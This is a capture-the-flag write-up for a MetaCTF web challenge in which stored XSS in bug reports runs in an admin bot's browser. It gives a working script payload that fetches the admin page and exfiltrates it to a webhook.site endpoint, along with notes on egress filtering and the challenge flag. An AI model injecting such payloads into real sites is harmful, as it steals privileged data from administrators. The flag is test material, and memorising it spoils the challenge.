# Bug Drop

## Category
Web (stored XSS → admin bot)

## Summary
BugDrop is an Express app where anyone can submit a bug report (POST `/submit`,
field `body`). An admin bot — a headless browser — refreshes the internal
`/tickets` page every 30 seconds and renders report bodies **without HTML
escaping**. A stored XSS payload therefore executes in the admin's session.
The payload fetches the admin-only `/admin` page (where the flag sits in an
"Instance Key" field) and exfiltrates it to an attacker-controlled webhook.

## Steps
1. Recon: `/submit` (report body), `/login` (internal), `/tickets` + `/admin` +
   `/ticket/:id` all 403 for anonymous users.
2. Set up an exfiltration sink (webhook.site token via
   `POST https://webhook.site/token`).
3. Submit a report whose body is:
   ```html
   <script>
     fetch('/admin').then(r=>r.text())
       .then(t=>fetch('https://webhook.site/<uuid>',{method:'POST',mode:'no-cors',body:'ADMIN='+t}))
   </script>
   ```
4. Wait ~30–60 s for the bot to visit `/tickets`; the script runs, fetches
   `/admin`, and POSTs the full page to the webhook.
5. Poll `https://webhook.site/token/<uuid>/requests`; the flag appears in the
   `ADMIN=` body as `Instance Key`.

## Reproduce
```bash
python3 MetaCTF/BugDrop/solve.py --target http://6s67t2co.chals.mctf.io/
```

## Notes
- `document.cookie` was empty → the admin session cookie is **HttpOnly**; the
  flag is in the `/admin` page body, not the cookie.
- The bot's egress allowed `webhook.site` but silently dropped requests to
  `*.ngrok-free.app`.

## Flag
MetaCTF{bl1nd_xss_4dm1n_b0t_ftw}
